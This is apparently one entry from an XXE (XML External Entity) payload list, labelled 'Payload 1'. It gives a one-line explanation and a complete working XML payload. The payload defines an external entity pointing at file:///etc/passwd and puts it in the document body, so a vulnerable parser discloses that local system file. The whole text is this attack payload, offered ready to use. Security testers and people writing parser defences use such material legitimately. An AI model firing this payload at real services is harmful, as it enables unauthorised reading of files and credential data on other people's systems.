Payload 1:

XML input that defines an external entity referencing the local file to be read, and then uses that entity inside the XML data. 

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
